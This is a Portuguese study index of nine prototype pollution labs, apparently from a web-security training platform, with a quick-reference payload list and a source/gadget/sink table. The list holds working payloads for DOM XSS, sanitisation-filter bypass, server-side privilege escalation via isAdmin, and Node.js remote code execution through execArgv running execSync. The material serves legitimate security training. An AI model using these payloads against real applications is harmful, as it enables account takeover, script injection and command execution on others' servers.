# Prototype Pollution — Índice de Labs

Vulnerabilidade JavaScript que permite adicionar propriedades arbitrárias ao `Object.prototype`, herdadas por todos os objetos. Explorada com gadgets para XSS client-side ou RCE server-side.

| # | Arquivo | Nome | Nível | Vetor |
|---|---------|------|-------|-------|
| 01 | [lab-01-dom-xss-transport-url.md](lab-01-dom-xss-transport-url.md) | DOM XSS via Client-Side Prototype Pollution | Practitioner | Client-side / Query string |
| 02 | [lab-02-browser-apis-define-property.md](lab-02-browser-apis-define-property.md) | Client-Side via Browser APIs | Practitioner | Client-side / defineProperty |
| 03 | [lab-03-flawed-sanitization-bypass.md](lab-03-flawed-sanitization-bypass.md) | Client-Side via Flawed Sanitization | Practitioner | Client-side / bypass `__pro__proto__to__` |
| 04 | [lab-04-third-party-libraries-dom-invader.md](lab-04-third-party-libraries-dom-invader.md) | Client-Side em Bibliotecas de Terceiros | Practitioner | Client-side / URL hash / DOM Invader |
| 05 | [lab-05-client-side-via-fetch.md](lab-05-client-side-via-fetch.md) | Client-Side via Fetch | Practitioner | Client-side / fetch() config |
| 06 | [lab-06-server-side-user-json.md](lab-06-server-side-user-json.md) | Server-Side via User JSON | Practitioner | Server-side / JSON body |
| 07 | [lab-07-server-side-without-reflection.md](lab-07-server-side-without-reflection.md) | Server-Side sem Reflexão de Propriedades | Practitioner | Server-side / status/json-spaces |
| 08 | [lab-08-server-side-bypass-input-filter.md](lab-08-server-side-bypass-input-filter.md) | Server-Side via Bypass de Filtro | Practitioner | Server-side / constructor.prototype |
| 09 | [lab-09-rce-server-side-execargv.md](lab-09-rce-server-side-execargv.md) | RCE via Server-Side Prototype Pollution | Expert | Server-side / execArgv / Node.js |

## Payloads de Referência Rápida

```javascript
// Client-side via URL
/?__proto__[transport_url]=data:,alert(1);//
/?__proto__[value]=data:,alert(1);
/?__proto__[hitCallback]=alert%28document.cookie%29

// Bypass de sanitização
/?__pro__proto__to__[transport_url]=data:,alert(1);
/?constconstructorructor[protoprototypetype][foo]=bar

// Server-side via JSON
{"__proto__": {"isAdmin": true}}
{"__proto__": {"json spaces": 10}}
{"__proto__": {"status": 555}}
{"constructor": {"prototype": {"isAdmin": true}}}

// RCE via execArgv
{"__proto__": {"execArgv": ["--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"]}}
```

## Componentes Necessários

| Componente | Descrição | Exemplos |
|---|---|---|
| **Source** | Onde o atacante injeta o payload | Query string, JSON no body, web messages |
| **Gadget** | Propriedade usada inseguramente | `transport_url`, `isAdmin`, `hitCallback`, `execArgv` |
| **Sink** | Onde o gadget é executado | `createElement('script')`, `setTimeout()`, `child_process.fork()` |
